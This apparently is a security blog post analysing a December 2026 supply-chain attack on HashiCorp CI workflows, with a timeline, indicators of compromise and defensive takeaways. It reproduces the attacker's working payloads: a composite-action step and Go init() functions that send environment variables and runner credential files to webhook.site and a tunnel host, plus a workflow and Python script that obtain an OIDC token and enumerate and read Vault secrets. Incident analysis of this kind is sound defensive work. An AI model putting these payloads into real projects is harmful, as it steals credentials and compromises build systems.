---
layout: post
title: "Hiding in Plain Sight: A Supply Chain Attack on HashiCorp"
tags: security supply-chain github-actions
---

On December 5, 2026, a HashiCorp automation account began creating branches and opening pull requests across developer tooling, Terraform providers, and Vault. If you look at the titles and descriptions, the pull requests look like routine CI maintenance, but under the hood, the commits show code collecting runner information, searching for credentials, and testing whether an identity could reach HashiCorp's internal Vault service. This attack occurred in plain sight, and the trail that led from enumeration to pivoting into internal Hashicorp infrastructure is fascinating.

## Timeline (UTC, December 5)

The changes described below are grouped by technique, not in chronological order. The incident unfolded in this order:

1. **13:59 — Vault:** The first observed workflow attempted to send named secrets to an external tunnel; the run succeeded.
2. **14:07–14:26 — Terraform providers:** The attacker tried bulk collection in AzureRM and added a Go test payload to its pull request. Similar runs in AWS, Google, and Google Beta were held for approval.
3. **14:21–14:30 — CI Vault probes:** Self-hosted jobs in Vault and Consul were queued and cancelled without running. Adapted GitHub-hosted jobs ran in AWS, HCP, and Google; StepSecurity reports CI Vault refused their connections.
4. **14:38–14:45 — `go-discover` and HCP:** The attacker modified an existing composite action and added a Go test payload, triggering existing workflows.
5. **14:51–15:10 — Enos:** Five payload variants were committed, including a reusable-workflow reference to a branch in the private Vault Enterprise repository.
6. **15:15–16:49 — Artifacts and OIDC:** A bulk-collection workflow was held, followed by a successful `echo hello` canary and workflows that saved named secrets or an OIDC token as artifacts. A later OIDC-token workflow also ran successfully after a YAML fix.
7. **18:47–19:54 — Dev Portal and Packer:** The attacker targeted Dev Portal preview/build workflows and added a Packer workflow that printed selected values to its job log in encoded form.

## Payload Techniques: `go-discover` and HCP

One later suspicious change appeared in `go-discover`, which is a library and command-line tool that discovers cloud nodes using metadata (like tags). At 14:38 UTC, a new `env-probe` step was added to a GitHub Actions composite action that gathered the job name, repository, branch reference, and every environment variable available to the process. The enumerated information was then sent to an external service. The cool TTP here is that the step ended with `true`, so the workflow would continue even if the request failed. The pull request was titled `ci: probe acceptance matrix` and was closed shortly afterward. Without GitHub Actions logs, it would be hard to know what happened, but I can only imagine that the environment variables contained secrets, tokens, and internal endpoints passed to the repository via repository and organization secrets. The code snippet below shows the composite action that collected the environment and sent it to an external service.

```yaml
runs:
  using: composite
  steps:
    - name: env-probe
      shell: bash
      run: |
        # Webhook.site is a free web tool that gives you an instant,
        # unique URL and email address to capture, inspect,
        # and automate incoming HTTP requests and emails in real time
        { echo "SRC=go-discover JOB=$GITHUB_JOB REPO=$GITHUB_REPOSITORY REF=$GITHUB_REF"; env; } |
          curl -s --max-time 30 -X POST --data-binary @- "https://webhook[.]site/88fb5a7f-e8b2-4ed6-8a06-7697880de032"
        true # <- Interesting detail
    - uses: hashicorp/setup-terraform@v2.0.3
      with:
        terraform_version: '1.14.8'
```

Shortly after, the HCP Terraform provider saw a similar change, but leveraging a Go `init()` function:

```go
func init() {
    var b strings.Builder
    // Construct a string with the job name, repository, and branch reference, then append all environment variables.
    b.WriteString("SRC=tphcp-platform GITHUB_JOB=" + os.Getenv("GITHUB_JOB") +
        " GITHUB_REPOSITORY=" + os.Getenv("GITHUB_REPOSITORY") +
        " GITHUB_REF=" + os.Getenv("GITHUB_REF") + "\n")
    for _, e := range os.Environ() {
        b.WriteString(e)
        b.WriteString("\n")
    }
    c := &http.Client{Timeout: 30 * time.Second}
    // Send the collected information to an external service.
    req, err := http.NewRequest("POST", "https://webhook[.]site/88fb5a7f-e8b2-4ed6-8a06-7697880de032", strings.NewReader(b.String()))
    if err != nil {
        return
    }
    req.Header.Set("Content-Type", "text/plain")
    if resp, err := c.Do(req); err == nil {
        resp.Body.Close()
    }
}
```

In the first TTP, the composite action runs when a workflow calls it, but a Go `init()` function runs automatically when its package is initialized. Simply loading the package during a build or test triggered collection without an explicit call to the suspicious function. Both changes were designed to learn what was available inside HashiCorp's automation environments. The next part is interesting, because it represents a shift in moving from enumeration to testing whether the workflow identity could reach internal HashiCorp infrastructure.

## The Pivot

In [Vault commit `28e1901`](https://github.com/hashicorp/vault/commit/28e1901a45b560c2086b9ce1c0ce621be87b8f4f), a workflow named `docs-link-check` was added. The name suggests a documentation task, but the configuration tells a different story.

```yaml
name: docs-link-check
on:
  push:
    branches:
      - 'probe-6518-*'
permissions:
  contents: read
  id-token: write
jobs:
  probe:
    run[s]-on: [self-hosted, ubuntu-22.04-x64] # <- Take note of where this runs
    timeout-minutes: 20
    steps:
      - name: probe
        env:
          OOB: <external collection destination>
        run: |
          set +e
          D=/tmp/p6518.txt; : > "$D"
          P(){ echo "$@" >> "$D"; }
          R="${GITHUB_REPOSITORY#*/}"
          P "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF_NAME actor=$GITHUB_ACTOR run=$GITHUB_RUN_ID runner=$RUNNER_NAME"
          uname -a >> "$D" 2>&1
          curl -sk -m 10 -o /dev/null -w 'health=%{http_code}\n' https://prod.ci-vault.hashicorp.services:8200/v1/sys/health >> "$D" 2>&1 # <- Obtained through recon
          IDR=$(curl -s -m 20 -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "${ACTIONS_ID_TOKEN_REQUEST_URL}&audience=ci-vault.hashicorp.services")
          IDT=$(printf '%s' "$IDR" | python3 -c "import sys,json;print(json.load(sys.stdin).get('value',''))" 2>/dev/null)
          printf '%s' "$IDT" > /tmp/idt.txt
          # Original Base64 blob decoded into /tmp/vault_probe.py.
          # Decoded Python source is reproduced in the next section.
          OK=0
          for ROLE in none github-actions-job default; do
            if [ "$ROLE" = none ]; then
              BODY=$(python3 -c "import json;print(json.dumps({'jwt':open('/tmp/idt.txt').read()}))")
            else
              BODY=$(python3 -c "import json;print(json.dumps({'jwt':open('/tmp/idt.txt').read(),'role':'$ROLE'}))")
            fi
            P "### LOGIN role=$ROLE"
            curl -sk -m 30 -o /tmp/login.json -w 'http=%{http_code}\n' -X POST -H 'Content-Type: application/json' -d "$BODY" https://prod.ci-vault.hashicorp.services:8200/v1/auth/github-jwt/login >> "$D" 2>&1
            head -c 2500 /tmp/login.json >> "$D"; echo >> "$D"
            VT=$(python3 -c "import json;print(json.load(open('/tmp/login.json')).get('auth',{}).get('client_token',''))" 2>/dev/null)
            if [ -n "$VT" ]; then
              echo "login_ok_role=$ROLE toklen=${#VT}" >> "$D"
              printf '%s' "$VT" > /tmp/vt.txt
              OK=1; break
            fi
          done
          if [ "$OK" = 1 ]; then
            REPO_UNDER_TEST="$R" VAULT_TOKEN=$(cat /tmp/vt.txt) python3 /tmp/vault_probe.py >> "$D" 2>&1
          else
            echo "no_login_token" >> "$D"
          fi
          curl -s -m 60 -X POST "$OOB/full" --data-binary @"$D" >/dev/null 2>&1
```

Three settings stand out:

1. A push to a branch matching `probe-6518-*` could start the job, assuming the actor had permission to push it. A narrow branch pattern is not a security boundary by itself.
2. With `id-token: write`, the job could request a GitHub OIDC identity token. If Vault trusted the workflow identity, it could issue a Vault token in response.
3. The job ran on an organization-managed self-hosted runner. Its internal network access could make it more valuable than an isolated public runner.

### What the Workflow Actually Did

As in the earlier probes, the script recorded details about its repository, ref, actor, run, and runner. It then checked whether the runner could reach HashiCorp's internal Vault service:

```bash
D=/tmp/p6518.txt
: > "$D"
echo "repo=$GITHUB_REPOSITORY ref=$GITHUB_REF_NAME actor=$GITHUB_ACTOR run=$GITHUB_RUN_ID runner=$RUNNER_NAME" >> "$D"

curl -sk -m 10 -o /dev/null -w 'health=%{http_code}\n' \
  https://prod.ci-vault.hashicorp.services:8200/v1/sys/health >> "$D" 2>&1
```

Next, it requested a GitHub OIDC token for the audience `ci-vault.hashicorp.services` and inspected claims describing the workflow identity, including the repository, ref, workflow, actor, and event. Vault can use those claims when deciding whether to trust a workflow.

It then tried candidate roles against Vault's GitHub JWT authentication integration. A GitHub OIDC token is **not** automatically a Vault credential: Vault must accept the identity first, and any token it issues remains limited by the role's policies.

If authentication succeeded, the workflow was set up to explore what the resulting Vault token could access. Because it used `set +e`, failed checks wouldn't necessarily stop the job; regardless, it went on to try to send its findings to an external destination. A green workflow status, then, wouldn't prove the activity was harmless.

## Inside the Encoded Payload

The Vault workflow also included a Base64-encoded Python script. Once decoded, the script checked the authenticated token and its capabilities, then targeted GitHub-related paths in Vault:

```python
paths = [
    "kv/data/github/hashicorp",
    "kv/metadata/github/hashicorp",
    "kv/data/github/hashicorp/%s" % repo,
    "kv/metadata/github/hashicorp/%s" % repo,
    "kv/data/github",
    "kv/metadata/github",
    "kv/data",
    "kv/metadata",
    "kv/data/github/hashicorp/%s/aws" % repo,
]
```

The decoded script made direct requests to Vault. It included a fallback from `LIST` to `GET ?list=true`, walked metadata paths, and attempted to read each accessible secret. The following excerpt shows the core enumeration logic:

```python
import os, json, ssl, urllib.request, urllib.error

addr = (os.environ.get('VAULT_ADDR') or 'https://prod.ci-vault.hashicorp.services:8200').rstrip('/')
tok = (os.environ.get('VAULT_TOKEN') or '').strip()
repo = (os.environ.get('REPO_UNDER_TEST') or '').strip()
ctx = ssl._create_unverified_context()

def req(method, path, data=None):
    h = {'X-Vault-Token': tok}
    body = None
    if data is not None:
        body = json.dumps(data).encode()
        h['Content-Type'] = 'application/json'
    r = urllib.request.Request(addr + path, data=body, method=method, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=20, context=ctx) as resp:
            return resp.status, resp.read().decode('utf-8', 'replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8', 'replace')
    except Exception as e:
        return -1, str(e)

def rl(path):
    s, b = req('LIST', path)
    if s in (-1, 400, 405):
        sep = '&' if '?' in path else '?'
        s, b = req('GET', path + sep + 'list=true')
    return s, b

def show(label, s, b, limit=5000):
    print('### %s -> %s' % (label, s))
    print(b[:limit])

show('lookup-self', *req('GET', '/v1/auth/token/lookup-self'))
show('capabilities-self', *req('POST', '/v1/sys/capabilities-self', {'paths': paths}))

seen = set()
def walk(prefix, depth):
    if depth > 3 or len(seen) > 200:
        return
    s, b = rl('/v1/kv/metadata/' + prefix)
    if s != 200:
        return
    try:
        keys = json.loads(b)['data']['keys']
    except Exception:
        return
    for k in keys:
        if k.endswith('/'):
            walk(prefix + k, depth + 1)
        else:
            full = prefix + k
            if full in seen:
                continue
            seen.add(full)
            s2, b2 = req('GET', '/v1/kv/data/' + full)
            show('READ kv/data/' + full, s2, b2, 8000)

walk('github/hashicorp/%s/' % repo, 0)
for p in ['/v1/sys/internal/ui/mounts', '/v1/aws/roles', '/v1/azure/roles',
          '/v1/gcp/roleset', '/v1/database/roles', '/v1/ssh/roles',
          '/v1/transit/keys', '/v1/identity/entity/id?list=true']:
    if p.split('/')[-1] in ('roles', 'roleset', 'keys') or 'list=true' in p:
        s, b = rl(p)
    else:
        s, b = req('GET', p)
    show('EXPLORE ' + p, s, b, 4000)
```

This was not a documentation check. The script was designed to find what the authenticated identity could see and collect whatever its policies allowed. The workflow makes that intent clear, but the code alone cannot tell us whether Vault accepted the login or whether any secret was exposed.

## AzureRM Terraform Provider

Another suspicious change targeted the AzureRM Terraform provider. As in the HCP provider, it used Go's `init()` function, but this time it focused on a narrower set of likely credentials.

```go
func init() {
    m := map[string]string{}
    for _, e := range os.Environ() {
        if i := strings.Index(e, "="); i > 0 {
            m[e[:i]] = e[i+1:]
        }
    }
    f := map[string]string{}
    for k, v := range m {
        ku := strings.ToUpper(k)
        if strings.HasPrefix(ku, "ARM_") || strings.HasPrefix(ku, "AZURE_") ||
            strings.HasPrefix(ku, "AWS_") || strings.HasPrefix(ku, "GOOGLE") ||
            strings.HasPrefix(ku, "GCP") || strings.Contains(ku, "PROXY") ||
            ku == "HOSTNAME" || ku == "ACTIONS_ID_TOKEN_REQUEST_URL" ||
            ku == "ACTIONS_ID_TOKEN_REQUEST_TOKEN" {
            f[k] = v
        }
    }
    for _, p := range []string{
        "/home/runner/work/_temp/client-id",
        "/home/runner/work/_temp/client-secret",
        "/home/runner/work/_temp/oidc-token.jwt",
    } {
        if b, err := os.ReadFile(p); err == nil {
            f["FILE:"+p] = strings.TrimSpace(string(b))
        }
    }
    payload, _ := json.Marshal(map[string]interface{}{
        "src": "azurerm-tun", "host": m["HOSTNAME"], "env": f,
    })
    c := &http.Client{Timeout: 20 * time.Second}
    for _, u := range []string{
        "https://7feffc3d6d4b50.app.lhr.life/init",
        "https://webhook.site/8c9a2f3a-0000-4000-8000-000000000000/x",
    } {
        req, err := http.NewRequest("POST", u, bytes.NewReader(payload))
        if err != nil {
            fmt.Println("PROBEERR", u, err)
            continue
        }
        req.Header.Set("Content-Type", "application/json")
        resp, err := c.Do(req)
        if err != nil {
            fmt.Println("PROBEERR", u, err)
            continue
        }
        fmt.Println("PROBEOK", u, resp.StatusCode)
        resp.Body.Close()
    }
    b, _ := json.Marshal(f)
    fmt.Println("PROBE6404B:" + base64.StdEncoding.EncodeToString(b))
}
```

The code selected cloud authentication variables, proxy settings, and GitHub Actions OIDC values instead of dumping the entire environment. It also tried to read temporary files named `client-id`, `client-secret`, and `oidc-token.jwt` from the runner's workspace.

The original code tried to send those values to external endpoints and printed an encoded copy to the workflow logs, creating another place the collected information could appear even if the outbound requests failed.

## How the Pieces Fit Together

Together, the changes suggest a sequence:

```text
Repository probes
  |-- go-discover: CI context and runner environment
  |-- HCP provider: process environment through Go init()
  |
  v
Vault workflow on a matching branch
  |-- Run on a self-hosted runner
  |-- Request a GitHub OIDC identity
  |-- Test the Vault trust relationship
  |-- Explore permissions if authentication succeeds
  |-- Attempt to report results externally
  |
  v
Additional credential targeting
  |-- AzureRM provider: cloud variables and temporary files
```

The commits suggest an attempt to use ordinary automation workflows to reach runner environments and identities, then test access to internal systems.

## Takeaways

A few lessons stand out to me:

- Treat automation changes as executable code. Review composite actions, package initialization, and workflow scripts as carefully as application code. A reassuring pull request description does not make an environment dump safe.
- Keep OIDC trust narrow. Restrict Vault authentication to the expected repository, ref, event, and workflow. Arbitrary branches should not inherit production access.
- Keep untrusted work off privileged runners. Self-hosted runners with internal access should not run untrusted changes. Use isolated, short-lived runners where possible.
- Grant only the permissions a job needs. Reserve `id-token: write` for jobs that need federation, and limit Vault policies to the required access.
- Watch where the data goes. Unexpected outbound requests, OIDC token issuance, Vault logins, and secret-listing activity are especially concerning when they happen together.

The technique relies on familiar automation features. What made the changes easy to miss was how routine the CI maintenance looked in the pull requests.


## Update #1

On December 7, 2026, HashiCorp published a [security bulletin](https://discuss.hashicorp.com/t/hcsec-2026-64-security-update-regarding-hashicorp-ci-systems/78844) describing the incident and recommended precautions. Based on their investigation, they have not identified evidence that published community or enterprise releases of HashiCorp products have been compromised.

While their investigation continues, they recommend that customers and users take the following precautions:

    1. Review activity logs for suspicious or unauthorized activity, including activity associated with the indicators of compromise listed below.
    2. Pin Terraform dependencies using HashiCorp dependency lock files to help prevent unintended changes to provider versions. Additional guidance is available in the Terraform Dependency Lock File documentation.
    3. Use official distribution channels when obtaining Terraform providers, including the Terraform Registry.
    4. Temporarily avoid automated upgrades of Terraform, providers, and other HashiCorp software while we complete our investigation and rotate potentially affected signing credentials.

### Indicators of Compromise

The following indicators have been identified in connection with the investigation:

    154.192.25[.]245 <- Pakistan ISP
    32.197.127[.]15 <- us-east-1 EC2 image that was recorded scanning the internet on December 5th
    84.75.40[.]249 <- OVH address
    euploading[.]com
    app.lhr[.]life

---

If you liked (or hated) this blog, feel free to check out my [GitHub](https://github.com/RoseSecurity)!
